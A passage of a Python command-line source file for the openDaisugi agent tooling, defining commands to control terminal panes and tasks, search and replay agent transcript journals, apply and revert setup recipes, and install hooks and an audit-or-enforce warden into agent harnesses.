    timeout: float = typer.Option(60.0, "--timeout", help="Seconds to wait."),
    backend: str = _BACKEND_OPT,
    data_dir: Path = _FLOOR_DATA_DIR_OPT,
    socket: Path = _SOCKET_OPT,
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Block until the pane reaches a state. Exit 1 on timeout, with the state it saw."""
    from opendaisugi.floor.registry import wait_for_state

    if until not in _VALID_UNTIL:
        _fail(
            f"no state {until!r}.",
            f"The floor waits for one of: {', '.join(_VALID_UNTIL)}.",
            f"Try: daisugi coppice wait {pane} --until working",
        )
    chosen = _floor_backend(backend, data_dir, socket)
    ref = _pane_ref(chosen, pane)
    event = _call_backend(wait_for_state, chosen, ref, until=until, timeout_s=timeout)
    if event is None:
        infos = {i.ref.id: i for i in _call_backend(chosen.list)}
        info = infos.get(pane)
        seen = info.state.state if info and info.state else "unknown"
        typer.echo(
            f"timed out after {timeout:g}s waiting for {until}. Last state: {seen}.", err=True
        )
        raise typer.Exit(code=1)
    if json_output:
        typer.echo(json.dumps({"pane": pane, "state": event.state, "source": event.source}))
        return
    typer.echo(f"{pane} is {event.state}, source {event.source}")


@coppice_app.command("read")
def coppice_read_cmd(
    pane: str = typer.Argument(..., help="Pane id."),
    source: str = typer.Option("visible", "--source", help="visible, recent, or detection."),
    backend: str = _BACKEND_OPT,
    data_dir: Path = _FLOOR_DATA_DIR_OPT,
    socket: Path = _SOCKET_OPT,
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Print what the pane shows. detection is exactly what the manifests see."""
    if source not in _READ_SOURCES:
        _fail(
            f"no read source {source!r}.",
            f"The floor reads one of: {', '.join(_READ_SOURCES)}.",
            f"Try: daisugi coppice read {pane} --source detection",
        )
    chosen = _floor_backend(backend, data_dir, socket)
    text = _call_backend(chosen.read, _pane_ref(chosen, pane), source=source)
    if json_output:
        typer.echo(json.dumps({"pane": pane, "source": source, "text": text}))
        return
    typer.echo(text, nl=False)


@coppice_app.command("send-keys")
def coppice_send_keys_cmd(
    pane: str = typer.Argument(..., help="Pane id."),
    keys: list[str] = typer.Argument(..., help="Key names: enter, ctrl+c, esc, tab, f1, or a."),
    backend: str = _BACKEND_OPT,
    data_dir: Path = _FLOOR_DATA_DIR_OPT,
    socket: Path = _SOCKET_OPT,
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Send key presses to a pane."""
    chosen = _floor_backend(backend, data_dir, socket)
    _call_backend(chosen.send_keys, _pane_ref(chosen, pane), list(keys))
    if json_output:
        typer.echo(json.dumps({"pane": pane, "keys": list(keys)}))
        return
    typer.echo(f"sent {' '.join(keys)} to {pane}")


@coppice_app.command("close")
def coppice_close_cmd(
    pane: str = typer.Argument(..., help="Pane id."),
    backend: str = _BACKEND_OPT,
    data_dir: Path = _FLOOR_DATA_DIR_OPT,
    socket: Path = _SOCKET_OPT,
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Close a pane."""
    chosen = _floor_backend(backend, data_dir, socket)
    _call_backend(chosen.close, _pane_ref(chosen, pane))
    if json_output:
        typer.echo(json.dumps({"pane": pane, "closed": True}))
        return
    typer.echo(f"closed {pane}")


task_app = typer.Typer(
    name="task",
    help="Tasks above panes: a name, a worktree, a parent, and the worst state under it.",
    no_args_is_help=True,
)
coppice_app.add_typer(task_app, name="task")


def _task_row(info) -> dict:
    return {
        "task": info.ref,
        "label": info.label,
        "parent": info.parent,
        "cwd": info.cwd,
        "worktree": info.worktree,
        "model": info.model,
        "state": info.state,
        "panes": list(info.panes),
    }


@task_app.command("create")
def coppice_task_create_cmd(
    label: str = typer.Option(..., "--label", help="The task's name. With --worktree, its branch."),
    parent: str = typer.Option(None, "--parent", help="Task id to put this task under."),
    cwd: Path = typer.Option(None, "--cwd", help="Directory the task runs in, or the repo."),
    worktree: bool = typer.Option(
        False, "--worktree", help="Add a git worktree beside the repo that holds --cwd."
    ),
    model: str = typer.Option(None, "--model", help="Model name for the task, or none."),
    backend: str = _BACKEND_OPT,
    data_dir: Path = _FLOOR_DATA_DIR_OPT,
    socket: Path = _SOCKET_OPT,
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Record a task and print its id. coppice only.

    --cwd is sent as an absolute path, so "." names this shell's directory
    and never the server's.
    """
    chosen = _floor_backend(backend, data_dir, socket)
    info = _call_backend(
        chosen.create_task,
        label,
        parent=parent,
        cwd=None if cwd is None else str(cwd.resolve()),
        worktree=worktree,
        model=model,
    )
    if json_output:
        typer.echo(json.dumps(_task_row(info)))
        return
    line = f"{info.ref}  {info.label}"
    if info.worktree:
        line += f"  worktree {info.worktree}"
    typer.echo(line)


@task_app.command("list")
def coppice_task_list_cmd(
    backend: str = _BACKEND_OPT,
    data_dir: Path = _FLOOR_DATA_DIR_OPT,
    socket: Path = _SOCKET_OPT,
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Every task, its parent, its state, and its panes."""
    chosen = _floor_backend(backend, data_dir, socket)
    rows = [_task_row(info) for info in _call_backend(chosen.list_tasks)]
    if json_output:
        typer.echo(json.dumps(rows, indent=2))
        return
    if not rows:
        typer.echo("no tasks. Start one with `daisugi coppice task create --label NAME`.")
        return
    typer.echo(f"{'task':<6}{'state':<10}{'parent':<8}{'label':<20}{'panes':<6}worktree")
    for row in rows:
        typer.echo(
            f"{row['task']:<6}{row['state'] or '-':<10}{row['parent'] or '-':<8}"
            f"{row['label'][:19]:<20}{len(row['panes']):<6}{row['worktree'] or '-'}"
        )


@task_app.command("close")
def coppice_task_close_cmd(
    task: str = typer.Argument(..., help="Task id."),
    keep_worktree: bool = typer.Option(
        False, "--keep-worktree", help="Leave the worktree on disk."
    ),
    backend: str = _BACKEND_OPT,
    data_dir: Path = _FLOOR_DATA_DIR_OPT,
    socket: Path = _SOCKET_OPT,
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Close a task, its descendants, and every pane under them.

    Without --keep-worktree a worktree with uncommitted changes refuses the
    whole close and nothing happens.
    """
    chosen = _floor_backend(backend, data_dir, socket)
    _call_backend(chosen.close_task, task, keep_worktree=keep_worktree)
    if json_output:
        typer.echo(json.dumps({"task": task, "closed": True}))
        return
    typer.echo(f"closed {task}")


def _exec_coppice(chosen, tail: list[str]) -> None:
    """Replace this process with the coppice binary, pointed at the backend's
    own server, with tail as the arguments after the global options."""
    if chosen.name != "coppice":
        if tail:
            verb = tail[0]
            typer.echo(f"{verb} is not on the {chosen.name} backend.", err=True)
            typer.echo(
                f"Use `{chosen.name} {verb}` for that substrate, or run "
                f"`coppice server start` and retry with --backend coppice.",
                err=True,
            )
        else:
            typer.echo(
                "The floor is the coppice binary. Run `coppice server start` "
                "and retry with --backend coppice.",
                err=True,
            )
        raise typer.Exit(code=1)
    # chosen is the CoppiceBackend the CLI just picked. Its own sock_path and
    # data_dir are the socket and data dir it was built with: --socket, then
    # floor.coppice_socket, then coppice's own default. The exec must point the
    # binary at that exact same server.
    argv = [
        "coppice",
        "--socket",
        str(chosen.sock_path),
        "--data-dir",
        str(chosen.data_dir),
    ] + tail
    build_hint = (
        "Build it: cd harness/coppice && mkdir -p build && go build -o build/coppice ./cmd/coppice"
    )
    # Resolved here, not left to exec: a missing binary is unreachable, exit
    # 3, with the build command, and the exec never runs against nothing.
    exe = shutil.which("coppice")
    if exe is None:
        typer.echo("coppice is not on PATH.", err=True)
        typer.echo(build_hint, err=True)
        raise typer.Exit(code=3)
    try:
        os.execvp(exe, argv)
    except OSError as exc:
        typer.echo(f"cannot run the coppice binary: {exc}.", err=True)
        typer.echo(build_hint, err=True)
        raise typer.Exit(code=3) from exc


@coppice_app.command("attach")
def coppice_attach_cmd(
    pane: str = typer.Argument(None, help="Pane id. Omit for the current one."),
    backend: str = _BACKEND_OPT,
    data_dir: Path = _FLOOR_DATA_DIR_OPT,
    socket: Path = _SOCKET_OPT,
) -> None:
    """Take over a pane full screen. Only the coppice backend has its own renderer."""
    chosen = _floor_backend(backend, data_dir, socket)
    _exec_coppice(chosen, ["attach"] + ([pane] if pane else []))


@coppice_app.command("herdr-bridge")
def coppice_herdr_bridge_cmd(
    pane: str = typer.Argument(..., help="The coppice pane id to show in Herdr."),
    data_dir: Path = _FLOOR_DATA_DIR_OPT,
    socket: Path = _SOCKET_OPT,
    herdr_config: Path = typer.Option(
        None, "--herdr-config", help="Herdr's config directory. Default: ~/.config/herdr."
    ),
    coppice: str = typer.Option("coppice", "--coppice", help="The coppice program Herdr runs."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show a coppice pane in Herdr: write the manifest, print the line to run."""
    from opendaisugi.floor import herdr_bridge
    from opendaisugi.floor.coppice_backend import default_socket_path

    configured = _floor_config(data_dir, socket).floor.coppice_socket
    # Herdr runs attach from its own directory, so the path must be absolute.
    sock = (Path(configured) if configured else default_socket_path()).absolute()
    cfg_dir = herdr_config if herdr_config is not None else herdr_bridge.default_config_dir()
    try:
        path = herdr_bridge.install(cfg_dir)
    except FileExistsError as exc:
        _fail(
            "the Herdr manifest was not written.",
            str(exc),
            "Try: move the file away, then run daisugi coppice herdr-bridge again.",
        )
    except OSError as exc:
        _fail(
            "the Herdr manifest was not written.",
            f"{cfg_dir}: {exc}",
            "Try: pass --herdr-config with a directory you can write.",
        )
    d = herdr_bridge.agent_definition(pane, sock, coppice)
    d["manifest_path"] = str(path)
    if json_output:
        typer.echo(json.dumps(d))
        return
    typer.echo(f"manifest: {path}")
    typer.echo("run this in the Herdr pane that should show it:")
    typer.echo("  " + shlex.join(d["herdr_run"]))
    typer.echo(d["note"])


@coppice_app.command("floor")
def coppice_floor_cmd(
    backend: str = _BACKEND_OPT,
    data_dir: Path = _FLOOR_DATA_DIR_OPT,
    socket: Path = _SOCKET_OPT,
) -> None:
    """Open the floor: the roster, a peek on one pane, and attach, from the coppice binary."""
    chosen = _floor_backend(backend, data_dir, socket)
    _exec_coppice(chosen, [])


@app.command("metrics", hidden=True)
def metrics_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    serve: bool = typer.Option(
        False, "--serve", help="Serve /metrics over HTTP for a Prometheus scraper."
    ),
    host: str = typer.Option("127.0.0.1", "--host", help="Bind host for --serve."),
    port: int = typer.Option(9188, "--port", help="Bind port for --serve."),
) -> None:
    """Prometheus metrics: exposition text on stdout, or an HTTP /metrics endpoint.

    Without --serve, prints the Prometheus text exposition once (pipe it into a
    node_exporter textfile collector, or just read it). With --serve, runs a tiny
    HTTP server your own Prometheus/Grafana scrapes — no new dependency, no
    bundled Grafana. The numbers are exactly what `daisugi dashboard` shows.
    """
    from opendaisugi.exporter import render_prometheus, serve_metrics

    if serve:
        typer.echo(f"serving Prometheus metrics at http://{host}:{port}/metrics (Ctrl-C to stop)")
        try:
            serve_metrics(data_dir, host=host, port=port)
        except KeyboardInterrupt:
            typer.echo("")
        return
    typer.echo(render_prometheus(data_dir), nl=False)


@journal_app.command("search")
def journal_search_cmd(
    query: str = typer.Argument(..., help="Free-text query to match against trace tasks."),
    data_dir: Path = typer.Option(
        DEFAULT_DATA_DIR,
        "--data-dir",
        help="Root data directory containing journal/",
    ),
    limit: int = typer.Option(10, "--limit", help="Maximum number of results."),
    json_output: bool = typer.Option(False, "--json", help="Emit result rows as JSON array."),
) -> None:
    """Semantic search over journal traces (requires [search] extra)."""
    from opendaisugi.journal import Journal

    journal = Journal(data_dir=data_dir)
    try:
        results = journal.search(query, limit=limit)
    except ImportError as e:
        typer.echo(str(e), err=True)
        raise typer.Exit(code=2)

    if json_output:
        payload = [t.model_dump(mode="json") for t in results]
        typer.echo(json.dumps(payload, indent=2))
        return

    if not results:
        typer.echo("(no matching traces)")
        return
    for t in results:
        status = "ok" if t.ok else "FAIL"
        typer.echo(f"{t.id}  [{status}]  {t.task}")


@journal_app.command("replay")
def journal_replay_cmd(
    trace_id: str = typer.Argument(..., help="Trace id (e.g. 2026-04-09-a1b2c3d4)."),
    data_dir: Path = typer.Option(
        DEFAULT_DATA_DIR,
        "--data-dir",
        help="Root data directory containing journal/",
    ),
    json_output: bool = typer.Option(False, "--json", help="Emit ReplayResult as JSON."),
) -> None:
    """Re-run verify() on a stored trace and report drift."""
    from opendaisugi.journal import Journal

    journal = Journal(data_dir=data_dir)
    try:
        replay = journal.replay(trace_id)
    except FileNotFoundError as e:
        typer.echo(f"Trace not found: {trace_id}")
        raise typer.Exit(code=2) from e

    if json_output:
        payload = {
            "trace_id": replay.trace_id,
            "original_ok": replay.original_ok,
            "replayed_ok": replay.replayed_ok,
            "drift": replay.drift,
            "original_result": replay.original_result.model_dump(mode="json"),
            "replayed_result": replay.replayed_result.model_dump(mode="json"),
        }
        typer.echo(json.dumps(payload, indent=2))
    else:
        if replay.drift:
            typer.echo(f"{replay.trace_id}: DRIFT detected")
            typer.echo(f"  original: ok={replay.original_ok}")
            typer.echo(f"  replayed: ok={replay.replayed_ok}")
            if replay.replayed_result.violations:
                typer.echo("  new violations:")
                for v in replay.replayed_result.violations:
                    typer.echo(f"    - [{v.stage}] {v.message}")
        else:
            typer.echo(f"{replay.trace_id}: no drift (ok={replay.original_ok})")

    raise typer.Exit(code=1 if replay.drift else 0)


@journal_app.command("stats")
def journal_stats_cmd(
    data_dir: Path = typer.Option(
        DEFAULT_DATA_DIR,
        "--data-dir",
        help="Root data directory containing journal/",
    ),
    json_output: bool = typer.Option(False, "--json", help="Emit JournalStats as JSON."),
) -> None:
    """Print aggregate stats from the journal index."""
    from opendaisugi.journal import Journal

    journal = Journal(data_dir=data_dir)
    stats = journal.stats()
    if json_output:
        typer.echo(json.dumps(asdict(stats), indent=2))
    else:
        typer.echo(f"total: {stats.total}")
        typer.echo(f"passed: {stats.passed}")
        typer.echo(f"failed: {stats.failed}")
        typer.echo(f"avg duration (ms): {stats.avg_duration_ms:.2f}")


# The harness ids `daisugi onboard` reads transcripts for.
_ONBOARD_HARNESSES = frozenset({"claude-code", "codex"})


@journal_app.command("parse")
def journal_parse_cmd(
    transcript: Path = typer.Argument(
        ...,
        exists=True,
        dir_okay=False,
        readable=True,
        help="Path to a Claude Code .jsonl transcript.",
    ),
    output: Path = typer.Option(
        ...,
        "-o",
        "--output",
        help="Path to write the episodes YAML/JSON file.",
    ),
    format_name: str = typer.Option(
        "claude-code",
        "--format",
        help="Parser format: claude-code | codex | pi | opencode (default: claude-code).",
    ),
    min_tools: int = typer.Option(
        3,
        "--min-tools",
        help="Merge episodes below this tool-call threshold.",
    ),
    max_tools: int = typer.Option(
        30,
        "--max-tools",
        help="LLM-split episodes above this tool-call threshold.",
    ),
    model: str = typer.Option(
        "anthropic/claude-sonnet-4-20250514",
        "--model",
        help="Model for LLM splitting (rarely needed).",
    ),
    json_output: bool = typer.Option(
        False,
        "--json",
        help="Write JSON instead of YAML.",
    ),
    llm: str | None = typer.Option(
        None,
        "--llm",
        help="LLM backend: api | claude-code. Default: auto-detect.",
    ),
) -> None:
    """Parse an agent transcript into episodes."""
    _check_llm_flag(llm)
    if llm is not None:
        os.environ["OPENDAISUGI_LLM_BACKEND"] = llm
    _echo_resolved(DEFAULT_DATA_DIR)
    try:
        parser = get_parser(format_name, min_tools=min_tools, max_tools=max_tools, model=model)
    except ValueError as e:
        typer.echo(str(e), err=True)
        raise typer.Exit(code=2) from e

    try:
        result = parser.parse(transcript)
    except Exception as e:
        typer.echo(f"Parse error: {e}", err=True)
        raise typer.Exit(code=2) from e

    payload = result.model_dump(mode="json", exclude_none=True)
    if json_output:
        output.write_text(json.dumps(payload, indent=2))
    else:
        output.write_text(yaml.safe_dump(payload, sort_keys=False))

    typer.echo(f"Parsed {len(result.episodes)} episodes to {output}")


@journal_app.command("ingest")
def journal_ingest_cmd(
    episodes_file: Path = typer.Argument(
        ...,
        exists=True,
        dir_okay=False,
        readable=True,
        help="Path to an episodes YAML/JSON file from 'journal parse'.",
    ),
    data_dir: Path = typer.Option(
        DEFAULT_DATA_DIR,
        "--data-dir",
        help="Root data directory containing journal/",
    ),
    dry_run: bool = typer.Option(
        False,
        "--dry-run",
        help="Show what would be ingested without LLM calls.",
    ),
    allow_shell_decomposition: bool | None = _DECOMPOSE_OPT,
    json_output: bool = typer.Option(
        False,
        "--json",
        help="Machine-readable JSON output.",
    ),
) -> None:
    """Ingest parsed episodes into the journal."""
    from opendaisugi.ingest import ingest_episodes

    try:
        raw = yaml.safe_load(episodes_file.read_text())
    except yaml.YAMLError as e:
        typer.echo(f"Invalid YAML: {e}", err=True)
        raise typer.Exit(code=2) from e

    try:
        parse_result = ParseResult(**raw)
    except Exception as e:
        typer.echo(f"Invalid episodes file: {e}", err=True)
        raise typer.Exit(code=2) from e

    decompose = _resolve_decompose(allow_shell_decomposition, data_dir / "config.yaml")
    _warn_if_decomposition_unusable(decompose)
    from opendaisugi.journal import Journal

    journal = Journal(data_dir=data_dir)
    summary = asyncio.run(
        ingest_episodes(
            parse_result,
            journal,
            dry_run=dry_run,
            allow_shell_decomposition=decompose,
        )
    )

    if json_output:
        payload = {
            "total": summary.total,
            "passed": summary.passed,
            "failed": summary.failed,
            "skipped": summary.skipped,
            "errored": summary.errored,
            "episodes": [
                {
                    "episode_id": e.episode_id,
                    "task": e.task,
                    "status": e.status,
                    "steps": e.steps,
                    "violations": e.violations,
                    "error": e.error,
                }
                for e in summary.episodes
            ],
        }
        typer.echo(json.dumps(payload, indent=2))
    else:
        for ep in summary.episodes:
            status = ep.status.ljust(7)
            detail = f"{ep.steps} steps"
            if ep.violations:
                detail += f", {ep.violations} violations"
            if ep.error:
                detail = ep.error
            typer.echo(f'{ep.episode_id}  {status} "{ep.task}" ({detail})')
        typer.echo("")
        verb = "Previewed" if dry_run else "Ingested"
        typer.echo(
            f"{verb} {summary.total} episodes from {episodes_file.name}"
            + (" (dry run — nothing written)" if dry_run else "")
        )
        typer.echo(f"  {summary.passed} {'would pass' if dry_run else 'passed'} verification")
        typer.echo(f"  {summary.failed} {'would fail' if dry_run else 'failed'} verification")
        typer.echo(f"  {summary.skipped} skipped (already in journal)")
        if summary.preview_skipped:
            typer.echo(f"  {summary.preview_skipped} too large to preview")
        if summary.errored:
            typer.echo(f"  {summary.errored} errored")

    if summary.errored > 0:
        raise typer.Exit(code=1)


recipe_app = typer.Typer(
    name="recipe",
    help="Recipes: named setups that run through install. List, show, apply, revert.",
    no_args_is_help=True,
)
app.add_typer(recipe_app, name="recipe", rich_help_panel="Warden")


def _recipe_or_exit(name: str) -> dict:
    from opendaisugi import recipes

    if name not in recipes.names():
        typer.echo(f"unknown recipe '{name}'. Recipes: {', '.join(recipes.names())}", err=True)
        raise typer.Exit(code=2)
    return recipes.load(name)


@recipe_app.command("list")
def recipe_list_cmd(
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """List the recipes."""
    from opendaisugi import recipes

    loaded = recipes.load_all()
    if json_output:
        typer.echo(
            json.dumps([{"name": r["name"], "title": r["title"], "doc": r["doc"]} for r in loaded])
        )
        return
    for r in loaded:
        typer.echo(f"{r['name']:<26}{r['title']}")


@recipe_app.command("show")
def recipe_show_cmd(
    name: str = typer.Argument(..., help="The recipe name. See: daisugi recipe list."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show a recipe: its slots, params and steps."""
    from opendaisugi import recipes

    recipe = _recipe_or_exit(name)
    if json_output:
        typer.echo(json.dumps(recipe, indent=2))
        return
    typer.echo(recipes.render_show(recipe))


def _parse_sets(sets: list[str] | None) -> dict[str, str]:
    out: dict[str, str] = {}
    for item in sets or []:
        key, sep, value = item.partition("=")
        if not sep or not key:
            typer.echo(f"--set needs KEY=VALUE, not '{item}'", err=True)
            raise typer.Exit(code=2)
        out[key] = value
    return out


@recipe_app.command("apply")
def recipe_apply_cmd(
    name: str = typer.Argument(..., help="The recipe name. See: daisugi recipe list."),
    sets: list[str] = typer.Option(None, "--set", help="A recipe param, KEY=VALUE. Repeatable."),
    yes: bool = typer.Option(
        False, "--yes", "-y", help="Write the changes. Without it: a dry run."
    ),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show what a recipe would write; with --yes, write it.

    Each step runs an install primitive. A receipt under <data>/recipes/ lets
    `daisugi recipe revert` undo the recipe.
    """
    from opendaisugi import recipes

    recipe = _recipe_or_exit(name)
    home = Path.home()
    try:
        params = recipes.resolve_params(recipe, _parse_sets(sets))
        plan = recipes.plan_apply(recipe, params, home=home)
    except ValueError as exc:
        typer.echo(str(exc), err=True)
        raise typer.Exit(code=2)
    if not yes:
        if json_output:
            typer.echo(json.dumps({"recipe": name, "dry_run": True, "steps": plan}, indent=2))
            return
        for line in recipes.render_plan(recipe, plan):
            typer.echo(line)
        typer.echo("Dry run. Add --yes to apply.")
        return
    from datetime import datetime, timezone

    from opendaisugi.install import move_old_state

    # The names of the warden and the router changed: move the owner's own
    # state once, before anything new is written (as `daisugi install` does).
    move_old_state(
        data_home(home=home),
        home,
        datetime.now(timezone.utc),
        sys.stderr if json_output else sys.stdout,
    )
    try:
        receipt = recipes.apply(recipe, params, home=home, out=typer.echo, quiet=json_output)
    except recipes.StepFailed as exc:
        typer.echo(f"step {exc.index} failed: {exc}", err=True)
        typer.echo(
            f"recipe stopped at step {exc.index}; nothing after it ran. "
            f"Run: daisugi recipe revert {name}",
            err=True,
        )
        raise typer.Exit(code=1)
    if json_output:
        typer.echo(json.dumps(receipt, indent=2))


@recipe_app.command("revert")
def recipe_revert_cmd(
    name: str = typer.Argument(..., help="The recipe name. See: daisugi recipe list."),
    yes: bool = typer.Option(False, "--yes", "-y", help="Undo the changes. Without it: a dry run."),
) -> None:
    """Undo a recipe from its receipt."""
    from opendaisugi import recipes

    home = Path.home()
    found = recipes.revert_plan(name, home=home)
    if found is None:
        typer.echo(
            f"nothing to revert: no receipt for '{name}' under {data_home(home=home) / 'recipes'}/",
            err=True,
        )
        raise typer.Exit(code=1)
    if recipes.unread_undo(found[1]):
        typer.echo(
            f"receipt for '{name}' holds a step this daisugi does not read; "
            f"nothing was changed. Remove {recipes.receipt_path(name, home)} by hand.",
            err=True,
        )
        raise typer.Exit(code=2)
    if not yes:
        for line in recipes.revert_lines(*found):
            typer.echo(line)
        typer.echo("Dry run. Add --yes to revert.")
        return
    if recipes.revert(name, home=home, out=typer.echo) == 2:
        typer.echo(
            f"Some steps were not undone. The receipt keeps them. Fix the cause, "
            f"then run: daisugi recipe revert {name}",
            err=True,
        )
        raise typer.Exit(code=1)
    typer.echo("Reverted. Receipt deleted.")


@app.command("install", rich_help_panel="Warden")
def install_cmd(
    dry_run: bool = typer.Option(
        False, "--dry-run", help="Show what would change without writing anything."
    ),
    yes: bool = typer.Option(False, "--yes", "-y", help="Skip confirmation prompt."),
    list_only: bool = typer.Option(
        False, "--list", help="List the components install can write, and stop."
    ),
    do_uninstall: bool = typer.Option(False, "--uninstall", help="Reverse all managed changes."),
    runtime: list[str] = typer.Option(
        None, "--runtime", help="Target named runtime(s) only, e.g. --runtime claude."
    ),
    harness: list[str] = typer.Option(
        None,
        "--harness",
        help="Install a loop harness's warden extension. Supported: pi, opencode. "
        "Independent of --runtime.",
    ),
    only: list[str] = typer.Option(
        None,
        "--only",
        help="Install only these components, comma-separated or repeated: skill, mcp, "
        "capture, instructions, warden, pando, router. Default: all but router. See --list.",
    ),
    enforce: bool = typer.Option(
        False,
        "--enforce/--audit",
        help="Warden mode: --enforce denies out-of-envelope calls; --audit (default) "
        "records them and allows.",
    ),
    ask: bool = typer.Option(
        False,
        "--ask/--no-ask",
        help="Hand an enforce-mode would-deny to a present operator for a bounded time "
        "before letting the deny stand (Claude Code only). Off by default; only "
        "meaningful together with --enforce.",
    ),
    router: bool = typer.Option(
        False,
        "--router/--no-router",
        help="Also point the harness at the local token-saving router (opt-in).",
    ),
    allow_shell_decomposition: bool | None = _DECOMPOSE_OPT,
    base_url: str = typer.Option(
        "http://127.0.0.1:8787",
        "--base-url",
        help="Router base_url to wire in when --router is set.",
    ),
    report: str = typer.Option(
        None,
        "--report",
        help="Report warden state (idle/working/blocked/done) to a floor host. "
        "herdr wires Stop + Notification hooks (Claude Code only). coppice "
        "records the preference in config.yaml. Nothing reports to it yet.",
    ),
    routing_mode: str = typer.Option(
        None,
        "--routing-mode",
        help="How the router picks the model for each turn: rules, switchyard, knn, model, or off. "
        "Saved as routing_mode in config.yaml. Leave it out to keep the current choice. "
        "Only meaningful together with --routing-mode.",
    ),
    efficient_model: str = typer.Option(
        None,
        "--efficient-model",
        help="The model id of Switchyard's efficient tier: a local model id, or a claude-* "
        "id on the Anthropic API. Needed with --routing-mode switchyard.",
    ),
    capable_model: str = typer.Option(
        None,
        "--capable-model",
        help="The model id of Switchyard's capable tier. Default: the value in config.yaml, "
        "claude-sonnet-5 at first.",
    ),
    api_key_env: str = typer.Option(
        None,
        "--api-key-env",
        help="Name an environment variable that holds a provider API key. Every "
        "Switchyard cloud tier then uses that key, billed per token. Without it, every "
        "cloud tier forwards your own login. An empty value clears the name.",
    ),
) -> None:
    """Wire openDaisugi into every detected agent harness.

    Detects Claude Code, Codex, Hermes, OpenClaw, agy, and sprig and installs
    six layers where supported:
    the opendaisugi-checklist skill (discovered on demand, so no per-session
    cost), the MCP tool server, a passive capture hook that feeds
    distillation, pathway-routing instructions, the warden hook in audit
    mode, which records every tool call and blocks only what breaks a
    standing rule, and the Pando memory (its MCP server, chat hooks, Hermes plugin and a follow service). All
    changes are idempotent, backed up, and reversible with --uninstall.

    --enforce makes the warden deny out-of-envelope calls; it needs a registered
    envelope (daisugi warden init). --router points the harness at the local
    token-saving router (Claude Code, OpenClaw and Codex; Hermes is reported
    as an honest gap). --only names the components to write; --list shows them.
    """
    if list_only:
        from opendaisugi.install import list_components

        typer.echo(list_components())
        return

    only_layers = None
    if only:
        from opendaisugi.install import component_layers

        try:
            only_layers = component_layers(only)
        except ValueError as exc:
            typer.echo(str(exc), err=True)
            raise typer.Exit(code=2)
        if not do_uninstall and not harness:
            from opendaisugi.install import Layer as _Layer

            if enforce and _Layer.WARDEN not in only_layers:
                typer.echo("--enforce needs the warden component: add warden to --only", err=True)
                raise typer.Exit(code=2)
            if router and _Layer.BASE_URL not in only_layers:
                typer.echo(
                    "--router is a component: add router to --only, or drop --router", err=True
                )
                raise typer.Exit(code=2)

    from opendaisugi.install import (
        DEFAULT_LAYERS,
        PANDO_UNIT_NAME,
        RESTART_LINE,
        Layer,
        _select_runtimes,
        detect_runtimes,
    )
    from opendaisugi.install import (
        install as _install,
    )
    from opendaisugi.install import (
        uninstall as _uninstall,
    )

    home = Path.home()

    if not do_uninstall:
        # The names of the warden and the router changed: move the owner's
        # own state once, before anything new is written.
        from datetime import datetime, timezone

        from opendaisugi.install import move_old_state

        move_old_state(
            data_home(home=home), home, datetime.now(timezone.utc), sys.stdout, dry_run=dry_run
        )

    if harness:
        if only:
            typer.echo("Note: --only does not apply to --harness.")
        from opendaisugi.install import (
            SUPPORTED_HARNESSES,
            harness_extension_targets,
            install_harness_extension,
            uninstall_harness_extension,
        )

        bad = [h for h in harness if h not in SUPPORTED_HARNESSES]
        if bad:
            typer.echo(
                f"error: unknown harness {bad[0]!r}. Supported: {', '.join(SUPPORTED_HARNESSES)}.",
                err=True,
            )
            raise typer.Exit(code=2)
        restart = {
            "pi": "Restart pi, or run /reload in an interactive session, for it to take effect.",
            "opencode": "Restart OpenCode for it to take effect.",
        }
        label = {"pi": "pi", "opencode": "OpenCode"}
        if do_uninstall:
            for h in harness:
                if dry_run:
                    for target in harness_extension_targets(h, home=home):
                        typer.echo(f"[{h}] would remove {target.parent if h == 'pi' else target}")
                    continue
                removed = uninstall_harness_extension(h, home=home)
                if removed:
                    typer.echo(f"[{h}] removed {len(removed)} file(s).")
                else:
                    typer.echo(f"[{h}] nothing was installed.")
            return
        if dry_run:
            for h in harness:
                for target in harness_extension_targets(h, home=home):
                    typer.echo(f"[{h}] would write {target}")
            return
        for h in harness:
            try:
                install_harness_extension(h, home=home)
            except ValueError as exc:
                typer.echo(f"[{h}] error: {exc}", err=True)
                raise typer.Exit(code=1)
            typer.echo(f"[{h}] warden extension installed. {restart[h]}")
        for h in harness:
            typer.echo(
                f"{label[h]} asks the warden in-process. The warden only watches until you set "
                "warden_mode: enforce. Start it with `daisugi start`."
            )
        return
    try:
        runtimes = _select_runtimes(runtime) if runtime else detect_runtimes(home=home)
    except ValueError as exc:
        typer.echo(f"Error: {exc}", err=True)
        raise typer.Exit(code=2)

    if not runtimes:
        typer.echo(
            "No supported agent runtimes detected (Claude Code, Codex, Hermes, OpenClaw, agy, sprig)."
        )
        typer.echo("Install one and re-run, or see docs/hook-integration.md for manual setup.")
        raise typer.Exit(code=0)

    if do_uninstall:
        unit_lines, prev_hook = _arm_pando_unit_hook(home)
        try:
            result = _uninstall(home=home, runtimes=runtimes, layers=only_layers)
        finally:
            _disarm_pando_unit_hook(prev_hook)
        _say_unit_lines(unit_lines)
        typer.echo(result.summary)
        if result.modified_files:
            typer.echo("\nReverted:")
            for f in result.modified_files:
                typer.echo(f"  {f}")
        if result.failures:
            raise typer.Exit(code=1)
        return

    # With no envelope registered, an enforce hook denies every call, so the
    # agent can do nothing at all. Refuse before anything is written.
    if enforce:
        from opendaisugi.warden import _envelopes_dir

        env_dir = _envelopes_dir(data_home(home=home) / "warden")
        if not (env_dir.exists() and any(env_dir.glob("*.json"))):
            typer.echo(ENFORCE_NEEDS_POLICY, err=True)
            raise typer.Exit(code=1)

    selected_layers = set(DEFAULT_LAYERS) if only_layers is None else set(only_layers)
    if router:
